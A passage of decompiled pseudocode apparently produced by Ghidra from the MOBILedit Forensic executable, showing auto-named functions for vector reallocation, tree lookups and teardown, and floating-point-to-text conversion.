    sVar6 = 0xffffffffffffffe7;
LAB_14042146a:
    lVar5 = FUN_140e361a4(sVar6);
    if (lVar5 == 0) goto LAB_1404215a5;
    puVar8 = (undefined4 *)(lVar5 + 0x27U & 0xffffffffffffffe0);
    *(longlong *)(puVar8 + -2) = lVar5;
  }
  else {
    uVar2 = (uVar2 >> 1) + uVar2;
    uVar11 = uVar1;
    if (uVar1 <= uVar2) {
      uVar11 = uVar2;
    }
    if (0x2aaaaaaaaaaaaaa < uVar11) {
LAB_1404215ac:
                    // WARNING: Subroutine does not return
      FUN_1400eab20();
    }
    uVar11 = uVar11 * 0x60;
    if (uVar11 == 0) {
      puVar8 = (undefined4 *)0x0;
    }
    else {
      if (0xfff < uVar11) {
        sVar6 = uVar11 + 0x27;
        if (sVar6 <= uVar11) goto LAB_1404215ac;
        goto LAB_14042146a;
      }
      puVar8 = (undefined4 *)FUN_140e361a4(uVar11);
    }
  }
  puVar10 = puVar8 + ((lVar7 >> 4) - (lVar7 >> 0x3f)) * 0x18;
  FUN_14042fef0(param_1,puVar10,param_3);
  if (param_2 == (undefined4 *)param_1[1]) {
    FUN_14042a1d0((undefined1 *)*param_1,(undefined1 *)param_1[1],puVar8,param_1);
  }
  else {
    FUN_14042a520((undefined4 *)*param_1,param_2,puVar8,param_1);
    FUN_14042a520(param_2,(undefined4 *)param_1[1],puVar10 + 0x18,param_1);
  }
  lVar5 = *param_1;
  if (lVar5 != 0) {
    lVar3 = param_1[1];
    for (; lVar5 != lVar3; lVar5 = lVar5 + 0x60) {
      FUN_1404370d0(lVar5);
    }
    pvVar4 = (void *)*param_1;
    pvVar9 = pvVar4;
    if ((0xfff < (ulonglong)(((param_1[2] - (longlong)pvVar4) / 0x60) * 0x60)) &&
       (pvVar9 = *(void **)((longlong)pvVar4 + -8),
       0x1f < (ulonglong)((longlong)pvVar4 + (-8 - (longlong)pvVar9)))) {
LAB_1404215a5:
                    // WARNING: Subroutine does not return
      _invalid_parameter_noinfo_noreturn();
    }
    thunk_FUN_140e3676c(pvVar9);
  }
  *param_1 = (longlong)puVar8;
  param_1[1] = (longlong)(puVar8 + uVar1 * 0x18);
  param_1[2] = uVar11 + (longlong)puVar8;
  return puVar10;
}


/* [VA: 0x1404215c0 | MOBILeditForensic.exe.c:678944] */
undefined8 * FUN_1404215c0(longlong *param_1,undefined8 *param_2,undefined8 *param_3)

{
  ulonglong uVar1;
  undefined8 uVar2;
  undefined8 *puVar3;
  longlong *plVar4;
  void *pvVar5;
  code *pcVar6;
  undefined8 *puVar7;
  longlong lVar8;
  ulonglong uVar9;
  ulonglong uVar10;
  undefined8 *puVar11;
  void *pvVar12;
  longlong *plVar13;
  undefined8 *puVar14;
  longlong lVar15;
  longlong lVar16;
  
  lVar15 = *param_1;
  lVar16 = (longlong)param_2 - lVar15 >> 3;
  lVar8 = param_1[1] - lVar15 >> 3;
  if (lVar8 == 0x1fffffffffffffff) {
    FUN_14043e8c0();
    pcVar6 = (code *)swi(3);
    puVar14 = (undefined8 *)(*pcVar6)();
    return puVar14;
  }
  uVar1 = lVar8 + 1;
  uVar9 = param_1[2] - lVar15 >> 3;
  if (0x1fffffffffffffff - (uVar9 >> 1) < uVar9) {
LAB_1404217f6:
                    // WARNING: Subroutine does not return
    FUN_1400eab20();
  }
  uVar9 = (uVar9 >> 1) + uVar9;
  uVar10 = uVar1;
  if (uVar1 <= uVar9) {
    uVar10 = uVar9;
  }
  if (0x1fffffffffffffff < uVar10) goto LAB_1404217f6;
  uVar9 = uVar10 * 8;
  if (uVar9 == 0) {
    puVar14 = (undefined8 *)0x0;
  }
  else if (uVar9 < 0x1000) {
    puVar14 = (undefined8 *)FUN_140e361a4(uVar9);
  }
  else {
    if (uVar9 + 0x27 <= uVar9) goto LAB_1404217f6;
    lVar15 = FUN_140e361a4(uVar9 + 0x27);
    if (lVar15 == 0) goto LAB_1404217ef;
    puVar14 = (undefined8 *)(lVar15 + 0x27U & 0xffffffffffffffe0);
    puVar14[-1] = lVar15;
  }
  uVar2 = *param_3;
  *param_3 = 0;
  puVar14[lVar16] = uVar2;
  puVar3 = (undefined8 *)param_1[1];
  puVar11 = (undefined8 *)*param_1;
  puVar7 = puVar14;
  if (param_2 == puVar3) {
    for (; puVar11 != puVar3; puVar11 = puVar11 + 1) {
      uVar2 = *puVar11;
      *puVar11 = 0;
      *puVar7 = uVar2;
      puVar7 = puVar7 + 1;
    }
  }
  else {
    for (; puVar11 != param_2; puVar11 = puVar11 + 1) {
      uVar2 = *puVar11;
      *puVar11 = 0;
      *puVar7 = uVar2;
      puVar7 = puVar7 + 1;
    }
    puVar3 = (undefined8 *)param_1[1];
    if (param_2 != puVar3) {
      lVar15 = lVar16 * 8 - (longlong)param_2;
      do {
        uVar2 = *param_2;
        *param_2 = 0;
        *(undefined8 *)((longlong)puVar14 + lVar15 + 8 + (longlong)param_2) = uVar2;
        param_2 = param_2 + 1;
      } while (param_2 != puVar3);
    }
  }
  plVar13 = (longlong *)*param_1;
  if (plVar13 != (longlong *)0x0) {
    plVar4 = (longlong *)param_1[1];
    for (; plVar13 != plVar4; plVar13 = plVar13 + 1) {
      puVar3 = (undefined8 *)*plVar13;
      if (puVar3 != (undefined8 *)0x0) {
        (**(code **)*puVar3)(puVar3,1);
      }
    }
    pvVar5 = (void *)*param_1;
    pvVar12 = pvVar5;
    if ((0xfff < (param_1[2] - (longlong)pvVar5 & 0xfffffffffffffff8U)) &&
       (pvVar12 = *(void **)((longlong)pvVar5 + -8),
       0x1f < (ulonglong)((longlong)pvVar5 + (-8 - (longlong)pvVar12)))) {
LAB_1404217ef:
                    // WARNING: Subroutine does not return
      _invalid_parameter_noinfo_noreturn();
    }
    thunk_FUN_140e3676c(pvVar12);
  }
  *param_1 = (longlong)puVar14;
  param_1[1] = (longlong)(puVar14 + uVar1);
  param_1[2] = (longlong)(puVar14 + uVar10);
  return puVar14 + lVar16;
}


/* [VA: 0x140421810 | MOBILeditForensic.exe.c:679060] */
longlong * FUN_140421810(longlong *param_1,longlong *param_2,uint *param_3)

{
  undefined8 *puVar1;
  undefined8 *puVar2;
  undefined8 *puVar3;
  undefined8 *puVar4;
  undefined8 *puVar5;
  
  puVar4 = (undefined8 *)*param_1;
  puVar1 = (undefined8 *)puVar4[1];
  puVar5 = puVar4;
  if (*(char *)((longlong)puVar1 + 0x19) == '\0') {
    puVar2 = puVar1;
    do {
      if (*(uint *)(puVar2 + 4) < *param_3) {
        puVar3 = (undefined8 *)puVar2[2];
      }
      else {
        if ((*(char *)((longlong)puVar4 + 0x19) != '\0') && (*param_3 < *(uint *)(puVar2 + 4))) {
          puVar4 = puVar2;
        }
        puVar3 = (undefined8 *)*puVar2;
        puVar5 = puVar2;
      }
      puVar2 = puVar3;
    } while (*(char *)((longlong)puVar3 + 0x19) == '\0');
  }
  if (*(char *)((longlong)puVar4 + 0x19) == '\0') {
    puVar1 = (undefined8 *)*puVar4;
  }
  if (*(char *)((longlong)puVar1 + 0x19) == '\0') {
    do {
      if (*param_3 < *(uint *)(puVar1 + 4)) {
        puVar2 = (undefined8 *)*puVar1;
        puVar4 = puVar1;
      }
      else {
        puVar2 = (undefined8 *)puVar1[2];
      }
      puVar1 = puVar2;
    } while (*(char *)((longlong)puVar2 + 0x19) == '\0');
  }
  *param_2 = (longlong)puVar5;
  param_2[1] = (longlong)puVar4;
  return param_2;
}


/* [VA: 0x1404218a0 | MOBILeditForensic.exe.c:679110] */
void FUN_1404218a0(longlong *param_1,undefined8 param_2)

{
  FUN_140421930(param_1,param_2,*(longlong **)(*param_1 + 8));
  thunk_FUN_140e3676c((void *)*param_1);
  return;
}


/* [VA: 0x1404218d0 | MOBILeditForensic.exe.c:679120] */
void FUN_1404218d0(longlong *param_1,undefined8 param_2)

{
  FUN_1404219c0(param_1,param_2,*(longlong **)(*param_1 + 8));
  thunk_FUN_140e3676c((void *)*param_1);
  return;
}


/* [VA: 0x140421900 | MOBILeditForensic.exe.c:679130] */
void FUN_140421900(longlong *param_1,undefined8 param_2)

{
  FUN_1403e9060(param_1,param_2,*(longlong **)(*param_1 + 8));
  thunk_FUN_140e3676c((void *)*param_1);
  return;
}


/* [VA: 0x140421930 | MOBILeditForensic.exe.c:679140] */
void FUN_140421930(undefined8 param_1,undefined8 param_2,longlong *param_3)

{
  char cVar1;
  longlong *plVar2;
  
  cVar1 = *(char *)((longlong)param_3 + 0x19);
  while (cVar1 == '\0') {
    FUN_140421930(param_1,param_2,(longlong *)param_3[2]);
    plVar2 = (longlong *)*param_3;
    FUN_14043e3e0(param_3 + 10);
    FUN_1404371b0((longlong)(param_3 + 4));
    thunk_FUN_140e3676c(param_3);
    param_3 = plVar2;
    cVar1 = *(char *)((longlong)plVar2 + 0x19);
  }
  return;
}


/* [VA: 0x1404219c0 | MOBILeditForensic.exe.c:679161] */
void FUN_1404219c0(undefined8 param_1,undefined8 param_2,longlong *param_3)

{
  char cVar1;
  longlong *plVar2;
  void *pvVar3;
  void *pvVar4;
  
  cVar1 = *(char *)((longlong)param_3 + 0x19);
  do {
    if (cVar1 != '\0') {
      return;
    }
    FUN_1404219c0(param_1,param_2,(longlong *)param_3[2]);
    plVar2 = (longlong *)*param_3;
    FUN_1404369e0(param_3 + 8);
    if (0xf < (ulonglong)param_3[7]) {
      pvVar3 = (void *)param_3[4];
      pvVar4 = pvVar3;
      if ((0xfff < param_3[7] + 1U) &&
         (pvVar4 = *(void **)((longlong)pvVar3 + -8),
         0x1f < (ulonglong)((longlong)pvVar3 + (-8 - (longlong)pvVar4)))) {
                    // WARNING: Subroutine does not return
        _invalid_parameter_noinfo_noreturn();
      }
      thunk_FUN_140e3676c(pvVar4);
    }
    param_3[6] = 0;
    param_3[7] = 0xf;
    *(undefined1 *)(param_3 + 4) = 0;
    thunk_FUN_140e3676c(param_3);
    cVar1 = *(char *)((longlong)plVar2 + 0x19);
    param_3 = plVar2;
  } while( true );
}


/* [VA: 0x140421a90 | MOBILeditForensic.exe.c:679199] */
void FUN_140421a90(undefined8 param_1,undefined8 param_2,longlong *param_3)

{
  char cVar1;
  longlong *plVar2;
  void *pvVar3;
  void *pvVar4;
  
  cVar1 = *(char *)((longlong)param_3 + 0x19);
  do {
    if (cVar1 != '\0') {
      return;
    }
    FUN_140421a90(param_1,param_2,(longlong *)param_3[2]);
    plVar2 = (longlong *)*param_3;
    FUN_1404369e0(param_3 + 8);
    if (0xf < (ulonglong)param_3[7]) {
      pvVar3 = (void *)param_3[4];
      pvVar4 = pvVar3;
      if ((0xfff < param_3[7] + 1U) &&
         (pvVar4 = *(void **)((longlong)pvVar3 + -8),
         0x1f < (ulonglong)((longlong)pvVar3 + (-8 - (longlong)pvVar4)))) {
                    // WARNING: Subroutine does not return
        _invalid_parameter_noinfo_noreturn();
      }
      thunk_FUN_140e3676c(pvVar4);
    }
    param_3[6] = 0;
    param_3[7] = 0xf;
    *(undefined1 *)(param_3 + 4) = 0;
    thunk_FUN_140e3676c(param_3);
    cVar1 = *(char *)((longlong)plVar2 + 0x19);
    param_3 = plVar2;
  } while( true );
}


/* [VA: 0x140421b60 | MOBILeditForensic.exe.c:679237] */
void FUN_140421b60(undefined8 param_1,undefined8 param_2,longlong *param_3)

{
  char cVar1;
  longlong *plVar2;
  
  cVar1 = *(char *)((longlong)param_3 + 0x19);
  while (cVar1 == '\0') {
    FUN_140421b60(param_1,param_2,(longlong *)param_3[2]);
    plVar2 = (longlong *)*param_3;
    FUN_1403ea910((longlong)(param_3 + 5));
    thunk_FUN_140e3676c(param_3);
    param_3 = plVar2;
    cVar1 = *(char *)((longlong)plVar2 + 0x19);
  }
  return;
}


/* [VA: 0x140421be0 | MOBILeditForensic.exe.c:679257] */
longlong FUN_140421be0(longlong *param_1,uint *param_2)

{
  undefined4 uVar1;
  bool bVar2;
  longlong local_28 [2];
  longlong local_18;
  
  FUN_140421e60(param_1,local_28,param_2);
  if (*(char *)(local_18 + 0x19) == '\0') {
    bVar2 = *param_2 < *(uint *)(local_18 + 0x20);
    if (*param_2 == *(uint *)(local_18 + 0x20)) {
      if (*(longlong *)(param_2 + 2) == *(longlong *)(local_18 + 0x28)) {
        uVar1 = FUN_14041eed0((undefined8 *)(param_2 + 4),(undefined8 *)(local_18 + 0x30));
        bVar2 = (bool)((byte)uVar1 >> 7);
      }
      else {
        bVar2 = *(longlong *)(param_2 + 2) < *(longlong *)(local_18 + 0x28);
      }
    }
    if (bVar2 == false) {
      return local_18;
    }
  }
  return *param_1;
}



// WARNING: Function: __security_check_cookie replaced with injection: security_check_cookie
// WARNING: Type propagation algorithm not settling


/* [VA: 0x140421ca0 | MOBILeditForensic.exe.c:679289] */
int * FUN_140421ca0(int *param_1,int *param_2,longlong *param_3)

{
  undefined8 *puVar1;
  bool bVar2;
  int *piVar3;
  undefined8 *puVar4;
  int iVar5;
  undefined8 *******pppppppuVar6;
  undefined8 *******pppppppuVar7;
  bool bVar8;
  ulonglong uVar9;
  undefined1 auStackY_98 [32];
  byte local_58;
  undefined8 *******local_50 [2];
  ulonglong local_40;
  ulonglong local_38;
  ulonglong local_30;
  
  local_30 = DAT_143526600 ^ (ulonglong)auStackY_98;
  bVar8 = false;
  uVar9 = local_38;
  pppppppuVar7 = local_50[0];
  do {
    if (param_1 == param_2) {
      return param_1;
    }
    piVar3 = param_1;
    if (0xf < *(ulonglong *)(param_1 + 6)) {
      piVar3 = *(int **)param_1;
    }
    local_50[0] = pppppppuVar7;
    local_38 = uVar9;
    if (*(longlong *)(param_1 + 4) == 6) {
      iVar5 = *piVar3 + -0x72657375;
      if (iVar5 == 0) {
        iVar5 = *(ushort *)(piVar3 + 1) - 0x305f;
      }
      if (iVar5 != 0) goto LAB_140421d38;
      bVar2 = true;
    }
    else {
LAB_140421d38:
      puVar1 = (undefined8 *)*param_3;
      if (0x7fffffffffffffff - puVar1[2] < 5) {
                    // WARNING: Subroutine does not return
        FUN_1400e7ad0();
      }
      puVar4 = puVar1;
      if (0xf < (ulonglong)puVar1[3]) {
        puVar4 = (undefined8 *)*puVar1;
      }
      FUN_140434dc0(local_50,(ulonglong)local_58,puVar1,"user_",5,puVar4,puVar1[2]);
      uVar9 = local_38;
      pppppppuVar7 = local_50[0];
      bVar8 = true;
      piVar3 = param_1;
      if (0xf < *(ulonglong *)(param_1 + 6)) {
        piVar3 = *(int **)param_1;
      }
      pppppppuVar6 = local_50;
      if (0xf < local_38) {
        pppppppuVar6 = local_50[0];
      }
      if ((local_40 < *(size_t *)(param_1 + 4)) ||
         (iVar5 = memcmp(pppppppuVar6,piVar3,*(size_t *)(param_1 + 4)), iVar5 != 0)) {
        bVar2 = false;
      }
      else {
        bVar2 = true;
      }
    }
    if ((bVar8) && (bVar8 = false, 0xf < uVar9)) {
      pppppppuVar6 = pppppppuVar7;
      if ((0xfff < uVar9 + 1) &&
         (pppppppuVar6 = (undefined8 *******)pppppppuVar7[-1],
         0x1f < (ulonglong)((longlong)pppppppuVar7 + (-8 - (longlong)pppppppuVar6)))) {
                    // WARNING: Subroutine does not return
        _invalid_parameter_noinfo_noreturn();
      }
      thunk_FUN_140e3676c(pppppppuVar6);
    }
    if (bVar2) {
      return param_1;
    }
    param_1 = param_1 + 8;
    uVar9 = local_38;
    pppppppuVar7 = local_50[0];
  } while( true );
}


/* [VA: 0x140421e60 | MOBILeditForensic.exe.c:679382] */
longlong * FUN_140421e60(longlong *param_1,longlong *param_2,uint *param_3)

{
  uint uVar1;
  longlong lVar2;
  undefined4 uVar3;
  undefined8 *puVar4;
  bool bVar5;
  
  lVar2 = *param_1;
  *(undefined4 *)(param_2 + 1) = 0;
  param_2[2] = lVar2;
  puVar4 = *(undefined8 **)(lVar2 + 8);
  *param_2 = (longlong)puVar4;
  if (*(char *)((longlong)puVar4 + 0x19) == '\0') {
    uVar1 = *param_3;
    do {
      *param_2 = (longlong)puVar4;
      bVar5 = *(uint *)(puVar4 + 4) < uVar1;
      if (*(uint *)(puVar4 + 4) == uVar1) {
        if (puVar4[5] == *(longlong *)(param_3 + 2)) {
          uVar3 = FUN_14041eed0(puVar4 + 6,(undefined8 *)(param_3 + 4));
          bVar5 = (bool)((byte)uVar3 >> 7);
        }
        else {
          bVar5 = (longlong)puVar4[5] < *(longlong *)(param_3 + 2);
        }
      }
      if (bVar5 == false) {
        param_2[2] = (longlong)puVar4;
        puVar4 = (undefined8 *)*puVar4;
      }
      else {
        puVar4 = (undefined8 *)puVar4[2];
      }
      *(uint *)(param_2 + 1) = (uint)(bVar5 == false);
    } while (*(char *)((longlong)puVar4 + 0x19) == '\0');
  }
  return param_2;
}


/* [VA: 0x140421f10 | MOBILeditForensic.exe.c:679425] */
longlong * FUN_140421f10(longlong *param_1,longlong *param_2,undefined8 *param_3)

{
  char cVar1;
  longlong lVar2;
  undefined4 uVar3;
  undefined8 *puVar4;
  bool bVar5;
  
  lVar2 = *param_1;
  *(undefined4 *)(param_2 + 1) = 0;
  param_2[2] = lVar2;
  puVar4 = *(undefined8 **)(lVar2 + 8);
  *param_2 = (longlong)puVar4;
  cVar1 = *(char *)((longlong)puVar4 + 0x19);
  while (cVar1 == '\0') {
    *param_2 = (longlong)puVar4;
    uVar3 = FUN_14041eed0(puVar4 + 4,param_3);
    bVar5 = -1 < (char)uVar3;
    if (bVar5) {
      param_2[2] = (longlong)puVar4;
      puVar4 = (undefined8 *)*puVar4;
    }
    else {
      puVar4 = (undefined8 *)puVar4[2];
    }
    *(uint *)(param_2 + 1) = (uint)bVar5;
    cVar1 = *(char *)((longlong)puVar4 + 0x19);
  }
  return param_2;
}


/* [VA: 0x140422070 | MOBILeditForensic.exe.c:679459] */
longlong * FUN_140422070(longlong *param_1,char *param_2,char *param_3,uint param_4,int param_5)

{
  uint uVar1;
  char *_Src;
  size_t _Size;
  
  uVar1 = param_4;
  if ((int)param_4 < 0) {
    if (param_2 == param_3) {
      *param_1 = (longlong)param_3;
      *(undefined4 *)(param_1 + 1) = 0x84;
      return param_1;
    }
    *param_2 = '-';
    param_2 = param_2 + 1;
    uVar1 = param_4 & 0x7fffffff;
  }
  if ((uVar1 & 0x7f800000) == 0x7f800000) {
    uVar1 = uVar1 & 0x7fffff;
    if (uVar1 == 0) {
      _Src = "inf";
      _Size = 3;
    }
    else if (((int)param_4 < 0) && (uVar1 == 0x400000)) {
      _Src = "nan(ind)";
      _Size = 8;
    }
    else if (uVar1 >> 0x16 == 0) {
      _Src = "nan(snan)";
      _Size = 9;
    }
    else {
      _Src = "nan";
      _Size = 3;
    }
    if ((longlong)param_3 - (longlong)param_2 < (longlong)_Size) {
      *param_1 = (longlong)param_3;
      *(undefined4 *)(param_1 + 1) = 0x84;
      return param_1;
    }
    memcpy(param_2,_Src,_Size);
    *(undefined4 *)(param_1 + 1) = 0;
    *param_1 = (longlong)(param_2 + _Size);
    return param_1;
  }
  if (param_5 == 4) {
    FUN_1404234a0(param_1,param_2,param_3,uVar1);
    return param_1;
  }
  FUN_1404237f0(param_1,param_2,param_3,uVar1,param_5);
  return param_1;
}


/* [VA: 0x1404221b0 | MOBILeditForensic.exe.c:679515] */
longlong *
FUN_1404221b0(longlong *param_1,char *param_2,char *param_3,undefined8 param_4,int param_5)

{
  longlong *plVar1;
  ulonglong uVar2;
  char *_Src;
  size_t _Size;
  undefined1 in_XMM3 [16];
  longlong local_18 [2];
  
  uVar2 = in_XMM3._0_8_;
  if (in_XMM3[7] < '\0') {
    if (param_2 == param_3) {
      *param_1 = (longlong)param_3;
      *(undefined4 *)(param_1 + 1) = 0x84;
      return param_1;
    }
    *param_2 = '-';
    param_2 = param_2 + 1;
    uVar2 = uVar2 & 0x7fffffffffffffff;
  }
  if ((uVar2 & 0x7ff0000000000000) == 0x7ff0000000000000) {
    if ((uVar2 & 0xfffffffffffff) == 0) {
      _Src = "inf";
      _Size = 3;
    }
    else if ((in_XMM3[7] < '\0') && ((uVar2 & 0xfffffffffffff) == 0x8000000000000)) {
      _Src = "nan(ind)";
      _Size = 8;
    }
    else if ((uVar2 & 0x8000000000000) == 0) {
      _Src = "nan(snan)";
      _Size = 9;
    }
    else {
      _Src = "nan";
      _Size = 3;
    }
    if ((longlong)param_3 - (longlong)param_2 < (longlong)_Size) {
      *param_1 = (longlong)param_3;
      *(undefined4 *)(param_1 + 1) = 0x84;
      return param_1;
    }
    memcpy(param_2,_Src,_Size);
    *(undefined4 *)(param_1 + 1) = 0;
    *param_1 = (longlong)(param_2 + _Size);
    return param_1;
  }
  if (param_5 == 4) {
    FUN_140423640(param_1,param_2,param_3,uVar2);
    return param_1;
  }
  plVar1 = FUN_14042eac0(local_18,param_2,param_3,uVar2,param_5);
  *param_1 = *plVar1;
  *(int *)(param_1 + 1) = (int)plVar1[1];
  return param_1;
}


/* [VA: 0x140422320 | MOBILeditForensic.exe.c:679576] */
longlong *
FUN_140422320(longlong *param_1,char *param_2,char *param_3,float param_4,int param_5,uint param_6)

{
  float fVar1;
  uint uVar2;
  char *_Src;
  size_t _Size;
  
  fVar1 = param_4;
  if ((int)param_4 < 0) {
    if (param_2 == param_3) {
      *param_1 = (longlong)param_3;
      *(undefined4 *)(param_1 + 1) = 0x84;
      return param_1;
    }
    *param_2 = '-';
    param_2 = param_2 + 1;
    fVar1 = ABS(param_4);
  }
  if (((uint)fVar1 & 0x7f800000) == 0x7f800000) {
    uVar2 = (uint)fVar1 & 0x7fffff;
    if (uVar2 == 0) {
      _Src = "inf";
      _Size = 3;
    }
    else if (((int)param_4 < 0) && (uVar2 == 0x400000)) {
      _Src = "nan(ind)";
      _Size = 8;
    }
    else if (uVar2 >> 0x16 == 0) {
      _Src = "nan(snan)";
      _Size = 9;
    }
    else {
      _Src = "nan";
      _Size = 3;
    }
    if ((longlong)param_3 - (longlong)param_2 < (longlong)_Size) {
      *param_1 = (longlong)param_3;
      *(undefined4 *)(param_1 + 1) = 0x84;
      return param_1;
    }
    memcpy(param_2,_Src,_Size);
    *(undefined4 *)(param_1 + 1) = 0;
    *param_1 = (longlong)(param_2 + _Size);
    return param_1;
  }
  if (param_5 == 1) {
    FUN_140423930(param_1,param_2,param_3,fVar1,param_6);
    return param_1;
  }
  if (param_5 != 2) {
    if (param_5 != 3) {
      FUN_140423010(param_1,param_2,param_3,(uint)fVar1,param_6);
      return param_1;
    }
    FUN_1404229e0(param_1,param_2,param_3,fVar1,param_6);
    return param_1;
  }
  FUN_140422920(param_1,param_2,param_3,fVar1,param_6);
  return param_1;
}


/* [VA: 0x1404224a0 | MOBILeditForensic.exe.c:679642] */
longlong *
FUN_1404224a0(longlong *param_1,char *param_2,char *param_3,undefined8 param_4,int param_5,
             uint param_6)

{
  ulonglong uVar1;
  char *_Src;
  size_t _Size;
  undefined1 in_XMM3 [16];
  
  uVar1 = in_XMM3._0_8_;
  if (in_XMM3[7] < '\0') {
    if (param_2 == param_3) {
      *param_1 = (longlong)param_3;
      *(undefined4 *)(param_1 + 1) = 0x84;
      return param_1;
    }
    *param_2 = '-';
    param_2 = param_2 + 1;
    uVar1 = uVar1 & 0x7fffffffffffffff;
  }
  if ((uVar1 & 0x7ff0000000000000) == 0x7ff0000000000000) {
    if ((uVar1 & 0xfffffffffffff) == 0) {
      _Src = "inf";
      _Size = 3;
    }
    else if ((in_XMM3[7] < '\0') && ((uVar1 & 0xfffffffffffff) == 0x8000000000000)) {
      _Src = "nan(ind)";
      _Size = 8;
    }
    else if ((uVar1 & 0x8000000000000) == 0) {
      _Src = "nan(snan)";
      _Size = 9;
    }
    else {
      _Src = "nan";
      _Size = 3;
    }
    if ((longlong)param_3 - (longlong)param_2 < (longlong)_Size) {
      *param_1 = (longlong)param_3;
      *(undefined4 *)(param_1 + 1) = 0x84;
      return param_1;
    }
    memcpy(param_2,_Src,_Size);
    *(undefined4 *)(param_1 + 1) = 0;
    *param_1 = (longlong)(param_2 + _Size);
    return param_1;
  }
  if (param_5 == 1) {
    FUN_140423990(param_1,param_2,param_3,uVar1,param_6);
    return param_1;
  }
  if (param_5 != 2) {
    if (param_5 != 3) {
      FUN_140423240(param_1,param_2,param_3,uVar1,param_6);
      return param_1;
    }
    FUN_140422cd0(param_1,param_2,param_3,uVar1,param_6);
    return param_1;
  }
  FUN_140422980(param_1,param_2,param_3,uVar1,param_6);
  return param_1;
}


/* [VA: 0x140422640 | MOBILeditForensic.exe.c:679708] */
longlong * FUN_140422640(longlong *param_1,char *param_2,char *param_3,uint param_4)

{
  ulonglong uVar1;
  uint uVar2;
  char *_Src;
  size_t _Size;
  char *local_18;
  undefined4 local_10;
  
  uVar2 = param_4;
  if ((int)param_4 < 0) {
    if (param_2 == param_3) {
      *param_1 = (longlong)param_3;
      *(undefined4 *)(param_1 + 1) = 0x84;
      return param_1;
    }
    *param_2 = '-';
    param_2 = param_2 + 1;
    uVar2 = param_4 & 0x7fffffff;
  }
  if ((uVar2 & 0x7f800000) == 0x7f800000) {
    uVar2 = uVar2 & 0x7fffff;
    if (uVar2 == 0) {
      _Src = "inf";
      _Size = 3;
    }
    else if (((int)param_4 < 0) && (uVar2 == 0x400000)) {
      _Src = "nan(ind)";
      _Size = 8;
    }
    else if (uVar2 >> 0x16 == 0) {
      _Src = "nan(snan)";
      _Size = 9;
    }
    else {
      _Src = "nan";
      _Size = 3;
    }
    if ((longlong)_Size <= (longlong)param_3 - (longlong)param_2) {
      memcpy(param_2,_Src,_Size);
      *param_1 = (longlong)(param_2 + _Size);
      *(undefined4 *)(param_1 + 1) = 0;
      return param_1;
    }
    *(undefined4 *)(param_1 + 1) = 0x84;
  }
  else {
    if (uVar2 == 0) {
      if (param_2 == param_3) {
        local_10 = 0x84;
      }
      else {
        *param_2 = '0';
        param_3 = param_2 + 1;
        local_10 = 0;
      }
    }
    else {
      uVar1 = FUN_14043fb30(uVar2 & 0x7fffff,uVar2 >> 0x17);
      FUN_14042edb0((longlong *)&local_18,param_2,(longlong)param_3,uVar1,0,uVar2 & 0x7fffff,
                    uVar2 >> 0x17);
      param_3 = local_18;
    }
    *(undefined4 *)(param_1 + 1) = local_10;
  }
  *param_1 = (longlong)param_3;
  return param_1;
}


/* [VA: 0x1404227c0 | MOBILeditForensic.exe.c:679780] */
longlong * FUN_1404227c0(longlong *param_1,char *param_2,char *param_3)

{
  longlong *plVar1;
  ulonglong uVar2;
  char *_Src;
  size_t _Size;
  undefined1 in_XMM3 [16];
  longlong local_18 [2];
  
  uVar2 = in_XMM3._0_8_;
  if (in_XMM3[7] < '\0') {
    if (param_2 == param_3) {
      *param_1 = (longlong)param_3;
      *(undefined4 *)(param_1 + 1) = 0x84;
      return param_1;
    }
    *param_2 = '-';
    param_2 = param_2 + 1;
    uVar2 = uVar2 & 0x7fffffffffffffff;
  }
  if ((uVar2 & 0x7ff0000000000000) == 0x7ff0000000000000) {
    if ((uVar2 & 0xfffffffffffff) == 0) {
      _Src = "inf";
      _Size = 3;
    }
    else if ((in_XMM3[7] < '\0') && ((uVar2 & 0xfffffffffffff) == 0x8000000000000)) {
      _Src = "nan(ind)";
      _Size = 8;
    }
    else if ((uVar2 & 0x8000000000000) == 0) {
      _Src = "nan(snan)";
      _Size = 9;
    }
    else {
      _Src = "nan";
      _Size = 3;
    }
    if ((longlong)param_3 - (longlong)param_2 < (longlong)_Size) {
      *param_1 = (longlong)param_3;
      *(undefined4 *)(param_1 + 1) = 0x84;
      return param_1;
    }
    memcpy(param_2,_Src,_Size);
    *(undefined4 *)(param_1 + 1) = 0;
    *param_1 = (longlong)(param_2 + _Size);
    return param_1;
  }
  plVar1 = FUN_14042eac0(local_18,param_2,param_3,uVar2,0);
  *param_1 = *plVar1;
  *(int *)(param_1 + 1) = (int)plVar1[1];
  return param_1;
}


/* [VA: 0x140422920 | MOBILeditForensic.exe.c:679836] */
undefined8 *
FUN_140422920(undefined8 *param_1,char *param_2,char *param_3,float param_4,uint param_5)

{
  undefined8 uVar1;
  undefined8 *extraout_RAX;
  undefined8 local_18 [2];
  
  if ((int)param_5 < 0) {
    param_5 = 6;
  }
  else if (999999999 < (int)param_5) {
    *param_1 = param_3;
    *(undefined4 *)(param_1 + 1) = 0x84;
    return param_1;
  }
  FUN_14042e500(local_18,param_2,param_3,(ulonglong)(double)param_4,param_5);
  uVar1 = *extraout_RAX;
  *(undefined4 *)(param_1 + 1) = *(undefined4 *)(extraout_RAX + 1);
  *param_1 = uVar1;
  return param_1;
}


/* [VA: 0x140422980 | MOBILeditForensic.exe.c:679861] */
undefined8 *
FUN_140422980(undefined8 *param_1,char *param_2,char *param_3,ulonglong param_4,uint param_5)

{
  undefined8 uVar1;
  undefined8 *extraout_RAX;
  undefined8 local_18 [2];
  
  if ((int)param_5 < 0) {
    param_5 = 6;
  }
  else if (999999999 < (int)param_5) {
    *param_1 = param_3;
    *(undefined4 *)(param_1 + 1) = 0x84;
    return param_1;
  }
  FUN_14042e500(local_18,param_2,param_3,param_4,param_5);
  uVar1 = *extraout_RAX;
  *(undefined4 *)(param_1 + 1) = *(undefined4 *)(extraout_RAX + 1);
  *param_1 = uVar1;
  return param_1;
}



// WARNING: Function: __security_check_cookie replaced with injection: security_check_cookie


/* [VA: 0x1404229e0 | MOBILeditForensic.exe.c:679888] */
undefined8 *
FUN_1404229e0(undefined8 *param_1,undefined1 *param_2,undefined1 *param_3,float param_4,int param_5)

{
  char cVar1;
  bool bVar2;
  int iVar3;
  int iVar4;
  uint uVar5;
  float *pfVar6;
  undefined8 *extraout_RAX;
  undefined1 (*pauVar7) [32];
  size_t sVar8;
  uint uVar9;
  undefined1 *_Dst;
  float *pfVar10;
  undefined1 (*_Src) [32];
  undefined1 (*pauVar11) [32];
  undefined1 auStackY_118 [32];
  undefined1 (*local_e8) [32];
  undefined4 uStack_e0;
  char local_d8 [117];
  char local_63 [11];
